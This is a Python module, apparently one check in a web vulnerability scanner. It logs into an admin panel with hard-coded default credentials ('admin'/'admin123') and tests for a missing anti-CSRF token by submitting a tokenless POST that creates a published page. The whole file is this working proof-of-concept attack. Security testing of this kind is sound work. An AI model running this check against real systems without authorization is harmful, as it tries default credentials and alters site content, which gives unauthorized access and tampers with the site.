import time

KEY = "csrf"
SHARED_SESSION = True   # requiere login admin


def run(attacker):
    attacker._start_clock()
    if not attacker._login_as("admin", "admin123"):
        return attacker._fail(KEY,
                              f"{attacker.base_url}/admin/pages/new",
                              description="No se pudo autenticar como admin.")

    url = f"{attacker.base_url}/admin/pages/new"
    r = attacker._get(url)
    if r is None:
        return attacker._fail(KEY, url, payload="POST sin token")

    if attacker._has_csrf_token(r.text):
        return attacker._fail(KEY, url, payload="POST sin token",
                              description="Formulario protegido con token CSRF.")

    slug = f"csrf-poc-{int(time.time())}"
    payload = {"title": "CSRF-PoC", "slug": slug,
               "content": "CSRF demo", "is_published": "on"}
    p = attacker._post(url, data=payload, allow_redirects=True)
    if p is None:
        return attacker._fail(KEY, url, payload="POST sin token",
                              description="No respondio a la POST sin token.")

    if p.status_code == 200 and ("csrf-poc" in p.text.lower()
                                 or "exitos" in p.text.lower()):
        return attacker._ok(
            KEY, url, payload="POST sin token CSRF",
            snippet="Pagina creada sin validacion de origen.",
            description="Formulario admin sin token anti-CSRF.",
            evidence={"created_slug": slug},
        )
    return attacker._fail(KEY, url, payload="POST sin token")
